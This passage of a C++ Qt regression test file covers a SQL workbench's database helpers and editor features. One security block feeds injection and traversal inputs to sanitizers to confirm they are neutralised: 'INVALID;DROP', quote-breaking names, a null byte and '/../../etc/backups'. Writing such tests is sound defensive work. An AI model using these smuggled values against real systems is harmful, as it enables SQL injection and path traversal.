                 QStringLiteral("SELECT TEXT FROM ALL_VIEWS WHERE OWNER = 'HR' AND VIEW_NAME = 'EMP_V'"));
    }

    // AB2 (primary-mirror#16695 + #16847): OceanBase Oracle source SQL & safe CLOB projection
    {
        QCOMPARE(quesail::oceanBaseOracleSourceSql(QStringLiteral("sys"), QStringLiteral("proc_a"), QStringLiteral("PACKAGE BODY")),
                 QStringLiteral("SELECT TEXT FROM ALL_SOURCE WHERE OWNER = 'SYS' AND NAME = 'PROC_A' AND TYPE = 'PACKAGE BODY' ORDER BY LINE"));
        QCOMPARE(quesail::oceanBaseSafeClobSelectExpr(QStringLiteral("payload"), quesail::DatabaseKind::OceanBaseOracle, 4000),
                 QStringLiteral("DBMS_LOB.SUBSTR(\"payload\", 4000, 1) AS \"payload\""));
        QCOMPARE(quesail::oceanBaseSafeClobSelectExpr(QStringLiteral("payload"), quesail::DatabaseKind::OceanBase, 2000),
                 QStringLiteral("LEFT(`payload`, 2000) AS `payload`"));
    }

    // AB3 (primary-mirror#16823): OpenGauss PG-dump sanitizer
    {
        const QString pgDump = QStringLiteral(
            "SET default_table_access_method = heap;\n"
            "SET idle_in_transaction_session_timeout = 0;\n"
            "CREATE TABLE items (id BIGINT GENERATED ALWAYS AS IDENTITY PRIMARY KEY, name TEXT);");
        QStringList notes;
        const QString adapted = quesail::sanitizePgDumpForOpenGauss(pgDump, &notes);
        QVERIFY(adapted.contains(QStringLiteral("-- [openGauss-compat] SET default_table_access_method")));
        QVERIFY(adapted.contains(QStringLiteral("-- [openGauss-compat] SET idle_in_transaction_session_timeout")));
        QVERIFY(adapted.contains(QStringLiteral("BIGSERIAL PRIMARY KEY")));
        QCOMPARE(notes.size(), 2);
    }

    // AB4 (primary-mirror#16689): MongoDB collection validation & listCollections command
    {
        QVERIFY(quesail::isValidMongoCollectionName(QStringLiteral("orders_2026")));
        QVERIFY(!quesail::isValidMongoCollectionName(QStringLiteral("system.users")));
        QVERIFY(!quesail::isValidMongoCollectionName(QStringLiteral("bad$name")));
        const QJsonObject cmd = quesail::mongoListCollectionsCommand(true, true);
        QCOMPARE(cmd.value(QStringLiteral("listCollections")).toInt(), 1);
        QVERIFY(cmd.value(QStringLiteral("nameOnly")).toBool());
        QVERIFY(cmd.value(QStringLiteral("filter")).isObject());
    }

    // AB5 (HeidiSQL#156): Composite multi-column FK jump WHERE builder
    {
        const QString whereSql = quesail::buildCompositeFkJumpFilterSql(
            {QStringLiteral("tenant_id"), QStringLiteral("user_id")},
            {QVariant(7), QVariant(QStringLiteral("u_99"))},
            quesail::DatabaseKind::PostgreSQL);
        QCOMPARE(whereSql, QStringLiteral("\"tenant_id\" = 7 AND \"user_id\" = 'u_99'"));
    }

    // AB6 (primary-mirror#16673): File Associations settings persistence
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString path = dir.filePath(QStringLiteral("settings.json"));
        ApplicationSettings saved;
        saved.fileAssociations.associateSql = true;
        saved.fileAssociations.associateParquet = true;
        saved.fileAssociations.associateCsv = true;
        saved.fileAssociations.associateDuckDb = false;
        saveApplicationSettings(path, saved);

        const ApplicationSettings loaded = loadApplicationSettings(path);
        QVERIFY(loaded.fileAssociations.associateSql);
        QVERIFY(loaded.fileAssociations.associateParquet);
        QVERIFY(loaded.fileAssociations.associateCsv);
        QVERIFY(!loaded.fileAssociations.associateDuckDb);
    }

    // AB7 (primary-mirror#16678): Remote backup object key & retention pruner
    {
        const QDateTime dt(QDate(2026, 12, 14), QTime(7, 30, 0), Qt::UTC);
        const QString key = quesail::buildRemoteBackupObjectKey(
            QStringLiteral("prod-backups"), QStringLiteral("Main PG"), QStringLiteral("orders_db"),
            QStringLiteral("sql.gz"), dt);
        QCOMPARE(key, QStringLiteral("prod-backups/Main_PG/orders_db_20261214T073000Z.sql.gz"));

        const qint64 dayMs = 86400000LL;
        const qint64 now = 100 * dayMs;
        const QVector<QPair<QString, qint64>> existing{
            {QStringLiteral("k_newest"), now - 1 * dayMs},
            {QStringLiteral("k_mid"), now - 5 * dayMs},
            {QStringLiteral("k_overcount"), now - 10 * dayMs},
            {QStringLiteral("k_expired"), now - 45 * dayMs}
        };
        const QStringList expired = quesail::selectExpiredBackupKeys(existing, {2, 30}, now);
        QCOMPARE(expired, (QStringList{QStringLiteral("k_expired"), QStringLiteral("k_overcount")}));
    }

    // AB8 (primary-mirror#16786): MariaDB/MySQL dump diagnostics & flag sanitizer
    {
        const QString diag = quesail::diagnoseDatabaseDumpError(
            quesail::DatabaseKind::MariaDB,
            QStringLiteral("mysqldump: Couldn't execute 'SHOW CREATE TABLE': KEY_PROVIDER_UNAVAILABLE"));
        QVERIFY(diag.contains(QStringLiteral("KEY_PROVIDER_UNAVAILABLE")));

        const QStringList rawArgs{QStringLiteral("--single-transaction"), QStringLiteral("--column-statistics=0"),
                                  QStringLiteral("--set-gtid-purged=OFF"), QStringLiteral("--databases")};
        const QStringList mariaArgs = quesail::sanitizeMysqlDumpArguments(quesail::DatabaseKind::MariaDB, rawArgs);
        QCOMPARE(mariaArgs, (QStringList{QStringLiteral("--single-transaction"), QStringLiteral("--databases")}));
        QCOMPARE(quesail::sanitizeMysqlDumpArguments(quesail::DatabaseKind::MySQL, rawArgs), rawArgs);
    }

    // AB9 (primary-mirror#16763): Multi-result-set summary
    {
        quesail::QueryResult f1, f2, f3;
        f1.columns = {QStringLiteral("id")}; f1.rows = {{1}, {2}};
        f2.affectedRows = 5;
        f3.columns = {QStringLiteral("name")}; f3.rows = {{QStringLiteral("alice")}};
        const auto sum = quesail::summarizeMultiResultBatch({f1, f2, f3});
        QCOMPARE(sum.totalFrames, 3);
        QCOMPARE(sum.tabularFrames, 2);
        QCOMPARE(sum.totalReturnedRows, qint64(3));
        QCOMPARE(sum.totalAffectedRows, qint64(5));
        QCOMPARE(sum.tabularIndices, (QVector<int>{0, 2}));
    }

    // AB10 (primary-mirror#16741): Tree scroll anchor capture & restore
    {
        QTreeWidget tree;
        for (int i = 0; i < 40; ++i) {
            auto* item = new QTreeWidgetItem(&tree);
            item->setText(0, QStringLiteral("conn_%1").arg(i));
            item->setData(0, Qt::UserRole, QStringLiteral("id_%1").arg(i));
            if (i == 25)
                tree.setCurrentItem(item);
        }
        tree.resize(200, 120);
        tree.show();
        const auto anchor = quesail::ui::captureTreeScrollAnchor(tree);
        QCOMPARE(anchor.currentItemKey, QStringLiteral("id_25"));

        tree.clear();
        for (int i = 0; i < 40; ++i) {
            auto* item = new QTreeWidgetItem(&tree);
            item->setText(0, QStringLiteral("conn_%1").arg(i));
            item->setData(0, Qt::UserRole, QStringLiteral("id_%1").arg(i));
        }
        quesail::ui::restoreTreeScrollAnchor(tree, anchor);
        QVERIFY(tree.currentItem() != nullptr);
        QCOMPARE(tree.currentItem()->data(0, Qt::UserRole).toString(), QStringLiteral("id_25"));
    }
}

void WorkbenchRegressionTest::testSprintABBugFixesAndRegressions() {
    // AB1/AB2 SQL quote escaping regressions
    {
        QCOMPARE(quesail::oracleViewSourceFallbackSql(QStringLiteral("o'brien"), QStringLiteral("v'1")),
                 QStringLiteral("SELECT TEXT FROM ALL_VIEWS WHERE OWNER = 'O''BRIEN' AND VIEW_NAME = 'V''1'"));
        QVERIFY(quesail::oceanBaseOracleSourceSql(QStringLiteral("app"), QStringLiteral("p1"), QStringLiteral("INVALID;DROP"))
                    .contains(QStringLiteral("TYPE = 'PROCEDURE'")));
    }

    // AB4 / AB5 / AB7 security & edge-case regressions
    {
        QVERIFY(!quesail::isValidMongoCollectionName(QString()));
        QVERIFY(!quesail::isValidMongoCollectionName(QString::fromLatin1("orders\0bad", 10)));
        QVERIFY(quesail::buildCompositeFkJumpFilterSql({QStringLiteral("a")}, {1, 2}, quesail::DatabaseKind::MySQL).isEmpty());

        const QDateTime dt(QDate(2026, 12, 14), QTime(7, 30, 0), Qt::UTC);
        const QString safeKey = quesail::buildRemoteBackupObjectKey(
            QStringLiteral("/../../etc/backups"), QStringLiteral("../prod"), QStringLiteral("app"), QStringLiteral("sql"), dt);
        QVERIFY(!safeKey.contains(QStringLiteral("..")));
        QVERIFY(!safeKey.startsWith(QLatin1Char('/')));
    }

    // Invalid object health classification, batch compile capabilities, & folder/schema actions
    {
        using quesail::CatalogNode;
        using quesail::CatalogObjectHealth;
        using quesail::DatabaseKind;
        using quesail::NodeAction;

        CatalogNode proc;
        proc.kind = QStringLiteral("procedure");
        proc.name = proc.object = QStringLiteral("P_CALC");
        proc.tableProperties[QStringLiteral("objectStatus")] = QStringLiteral("INVALID");
        QCOMPARE(quesail::catalogObjectHealth(proc), CatalogObjectHealth::Invalid);

        proc.tableProperties[QStringLiteral("objectStatus")] = QStringLiteral("COMPILATION_ERROR");
        QCOMPARE(quesail::catalogObjectHealth(proc), CatalogObjectHealth::Invalid);

        proc.tableProperties[QStringLiteral("objectStatus")] = QStringLiteral("VALID");
        QCOMPARE(quesail::catalogObjectHealth(proc), CatalogObjectHealth::Normal);

        CatalogNode pkg;
        pkg.kind = QStringLiteral("package");
        pkg.name = pkg.object = QStringLiteral("PKG_API");
        pkg.tableProperties[QStringLiteral("objectStatus")] = QStringLiteral("BODY_INVALID");
        QCOMPARE(quesail::catalogObjectHealth(pkg), CatalogObjectHealth::Warning);

        CatalogNode mv;
        mv.kind = QStringLiteral("materializedView");
        mv.name = mv.object = QStringLiteral("MV_SALES");
        mv.tableProperties[QStringLiteral("objectStatus")] = QStringLiteral("NEEDS_COMPILE");
        QCOMPARE(quesail::catalogObjectHealth(mv), CatalogObjectHealth::Warning);

        CatalogNode trgFallback;
        trgFallback.kind = QStringLiteral("trigger");
        trgFallback.name = QStringLiteral("TRG_AUDIT");
        trgFallback.detail = QStringLiteral("ORDERS · INVALID");
        QCOMPARE(quesail::catalogObjectHealth(trgFallback), CatalogObjectHealth::Invalid);

        CatalogNode folder;
        folder.kind = QStringLiteral("views");
        folder.tableProperties[QStringLiteral("objectStatus")] = QStringLiteral("INVALID");
        QCOMPARE(quesail::catalogObjectHealth(folder), CatalogObjectHealth::Normal);

        QVERIFY(quesail::supportsBatchCompile(DatabaseKind::Oracle));
        QVERIFY(quesail::supportsBatchCompile(DatabaseKind::Dameng));
        QVERIFY(quesail::supportsBatchCompile(DatabaseKind::YashanDb));
        QVERIFY(quesail::supportsBatchCompile(DatabaseKind::Db2));
        QVERIFY(quesail::supportsBatchCompile(DatabaseKind::PostgreSQL));
        QVERIFY(!quesail::supportsBatchCompile(DatabaseKind::SQLite));

        QVERIFY(quesail::supportsNativeInvalidObjectQuery(DatabaseKind::Oracle));
        QVERIFY(quesail::supportsNativeInvalidObjectQuery(DatabaseKind::Dameng));
        QVERIFY(quesail::supportsNativeInvalidObjectQuery(DatabaseKind::YashanDb));
        QVERIFY(quesail::supportsNativeInvalidObjectQuery(DatabaseKind::Db2));
        QVERIFY(!quesail::supportsNativeInvalidObjectQuery(DatabaseKind::PostgreSQL));

        for (const auto driver : {DatabaseKind::Oracle, DatabaseKind::Dameng, DatabaseKind::OceanBaseOracle}) {
            for (const char *kind : {"schema", "views", "materializedViews", "functions", "procedures", "triggers", "packages"}) {
                CatalogNode n;
                n.kind = QString::fromLatin1(kind);
                n.schema = QStringLiteral("APP_USER");
                n.name = n.schema;
                const bool expected = !((driver == DatabaseKind::OceanBaseOracle || driver == DatabaseKind::Dameng) && n.kind == QLatin1String("materializedViews"));
                QCOMPARE(quesail::nodeActions(n, true, driver).contains(NodeAction::BatchCompileInvalid), expected);
            }
            CatalogNode sysSchema;
            sysSchema.kind = QStringLiteral("schema");
            sysSchema.schema = QStringLiteral("SYS");
            sysSchema.name = QStringLiteral("SYS");
            QVERIFY(!quesail::nodeActions(sysSchema, true, driver).contains(NodeAction::BatchCompileInvalid));
        }

        const QString yashanQuery = quesail::invalidObjectsQuerySql(DatabaseKind::YashanDb, QStringLiteral("APP_USER"));
        QVERIFY(yashanQuery.contains(QStringLiteral("SYS.ALL_OBJECTS"), Qt::CaseInsensitive));
        QCOMPARE(quesail::buildCompileObjectSql(DatabaseKind::YashanDb,
                     {QStringLiteral("APP"), QStringLiteral("FN_TAX"), QStringLiteral("FUNCTION"), QStringLiteral("INVALID")}),
                 QStringLiteral("ALTER FUNCTION \"APP\".\"FN_TAX\" COMPILE"));
    }

    // Phase 27: SqlEditor scope-safe atomic symbol rename + collision guard + Chinese literal preservation
    {
        SqlEditor editor;
        editor.setDiagnosticContext(quesail::DatabaseKind::PostgreSQL, QStringLiteral("app"), QStringLiteral("public"));
        const QString sql = QStringLiteral(
            "SELECT '用户u', u.id FROM users u WHERE EXISTS (SELECT 1 FROM orders u WHERE u.user_id = 1);");
        editor.setPlainText(sql);
        QTextCursor c = editor.textCursor();
        c.setPosition(int(sql.indexOf(QStringLiteral("u.user_id"))));
        editor.setTextCursor(c);
        QVERIFY(editor.renameSymbolAtCursor(QStringLiteral("ord")));
        QCOMPARE(editor.toPlainText(),
                 QStringLiteral("SELECT '用户u', u.id FROM users u WHERE EXISTS (SELECT 1 FROM orders ord WHERE ord.user_id = 1);"));
        // Single atomic undo restores original SQL completely
        editor.undo();
        QCOMPARE(editor.toPlainText(), sql);

        // Collision rejection against sibling alias in same scope
        const QString colSql = QStringLiteral("SELECT u.id, o.id FROM users u JOIN orders o ON o.user_id = u.id;");
        editor.setPlainText(colSql);
        QTextCursor c2 = editor.textCursor();
        c2.setPosition(int(colSql.indexOf(QStringLiteral("u.id"))));
        editor.setTextCursor(c2);
        QVERIFY(!editor.renameSymbolAtCursor(QStringLiteral("o")));
        QCOMPARE(editor.toPlainText(), colSql);
    }

    // Phase 31: CST selection chain on incomplete SQL, SqlEditorArea breadcrumbs & lint rule JSON settings
    {
        auto *editor = new SqlEditor;
        QToolButton outlineToggle;
        SqlEditorArea area(editor, &outlineToggle, false);
        editor->setDiagnosticContext(quesail::DatabaseKind::PostgreSQL, QStringLiteral("app"), QStringLiteral("public"));

        const QString brokenSql = QStringLiteral("SELECT (a + b FROM t1; SELECT id FROM users;");
        editor->setPlainText(brokenSql);
        QTextCursor cur = editor->textCursor();
        cur.setPosition(int(brokenSql.indexOf(QLatin1Char('b'))));
        editor->setTextCursor(cur);
        QVERIFY(editor->expandAstSelection());
        QVERIFY(editor->textCursor().hasSelection());
        while (!editor->textCursor().selectedText().contains(QStringLiteral("FROM t1")) && editor->expandAstSelection()) {}
        QVERIFY(editor->textCursor().selectedText().contains(QStringLiteral("FROM t1")));
        QVERIFY(editor->shrinkAstSelection());

        const QString cteSql = QStringLiteral(
            "WITH cte AS (SELECT id FROM users WHERE active = 1) SELECT id FROM cte WHERE id > 0;");
        editor->setPlainText(cteSql);
        QTextCursor innerCur = editor->textCursor();
        innerCur.setPosition(int(cteSql.indexOf(QStringLiteral("active = 1"))));
        editor->setTextCursor(innerCur);
        area.setBreadcrumbsEnabled(true); area.refreshBreadcrumbsNow();
        const QStringList crumbs = area.breadcrumbLabels();
        QVERIFY(crumbs.size() >= 4);
        QVERIFY(crumbs.contains(QStringLiteral("WITH")));
        QVERIFY(crumbs.contains(QStringLiteral("CTE cte")));
        QVERIFY(crumbs.contains(QStringLiteral("WHERE")));

        ApplicationSettings s;
        s.sqlLintRuleConfigJson = QStringLiteral("{\"QSQL001\":\"off\",\"QSQL006\":\"error\"}");
        QVERIFY(!s.sqlLintRuleConfigJson.isEmpty());
    }

    // Desktop v5.1: persistent IncrementalCstSession, semantic Inlay Hints + paintEvent, and Workspace Find Usages / Rename
    {
        auto *editor = new SqlEditor;
        QToolButton outlineToggle;
        SqlEditorArea area(editor, &outlineToggle, false);
        editor->setDiagnosticContext(quesail::DatabaseKind::PostgreSQL, QStringLiteral("app"), QStringLiteral("public"));
        editor->resize(640, 260);

        const QString multiStmt = QStringLiteral(
            "SELECT 1;\nSELECT 2;\nSELECT id FROM users WHERE active = 1;\nSELECT 4;\nSELECT 5;\n");
        editor->setPlainText(multiStmt);
        QVERIFY(editor->currentCstRoot() != nullptr);

        QTextCursor editCur = editor->textCursor();
        editCur.setPosition(int(multiStmt.indexOf(QStringLiteral("active = 1"))) + 9);
        editCur.deletePreviousChar();
        editCur.insertText(QStringLiteral("2"));
        editor->setTextCursor(editCur);
        const auto cstStats = editor->lastCstEditStats();
        QVERIFY(cstStats.reusedSubtrees >= 3);
        area.setBreadcrumbsEnabled(true); area.refreshBreadcrumbsNow();
        QVERIFY(!area.breadcrumbLabels().isEmpty());

        const QString inlaySql = QStringLiteral(
            "INSERT INTO users (id, email) VALUES (1, 'a@b.c');\n"
            "SELECT id, email FROM users ORDER BY 2;");
        editor->setPlainText(inlaySql);
        editor->refreshInlayHintsNow();
        const auto hints = editor->inlayHints();
        QVERIFY(!hints.isEmpty());
        const QPixmap painted = editor->grab();
        QVERIFY(!painted.isNull());

        SqlEditor editor2;
        editor2.setDiagnosticContext(quesail::DatabaseKind::PostgreSQL, QStringLiteral("app"), QStringLiteral("public"));
        editor->setPlainText(QStringLiteral("SELECT id, email FROM users WHERE active = 1;"));
        editor2.setPlainText(QStringLiteral("CREATE VIEW v_users AS SELECT id FROM users;"));

        QVector<WorkspaceSqlDocument> docs;
        {
            const auto [d1, l1] = editor->sqlCompilerContext();
            docs.push_back({QStringLiteral("tab://query/0"), QStringLiteral("Query 1"),
                            quesail::sql::compiler::WorkspaceDocKind::QueryTab,
                            d1, l1, editor->toPlainText(), editor});
            const auto [d2, l2] = editor2.sqlCompilerContext();
            docs.push_back({QStringLiteral("db://p/public/v_users"), QStringLiteral("v_users"),
                            quesail::sql::compiler::WorkspaceDocKind::DatabaseView,
                            d2, l2, editor2.toPlainText(), &editor2});
        }
        SqlWorkspaceUsagesDialog usages(QStringLiteral("users"), QString{}, docs);
        QVERIFY(usages.impactReport().readCount >= 1);
        QVERIFY(usages.impactReport().viewDependencyCount >= 1);
        QVERIFY(usages.hitCount() >= 2);
        const int replaced = usages.applyWorkspaceRename(QStringLiteral("customers"));
        QVERIFY(replaced >= 2);
        QCOMPARE(editor->toPlainText(), QStringLiteral("SELECT id, email FROM customers WHERE active = 1;"));
        QCOMPARE(editor2.toPlainText(), QStringLiteral("CREATE VIEW v_users AS SELECT id FROM customers;"));
    }
}
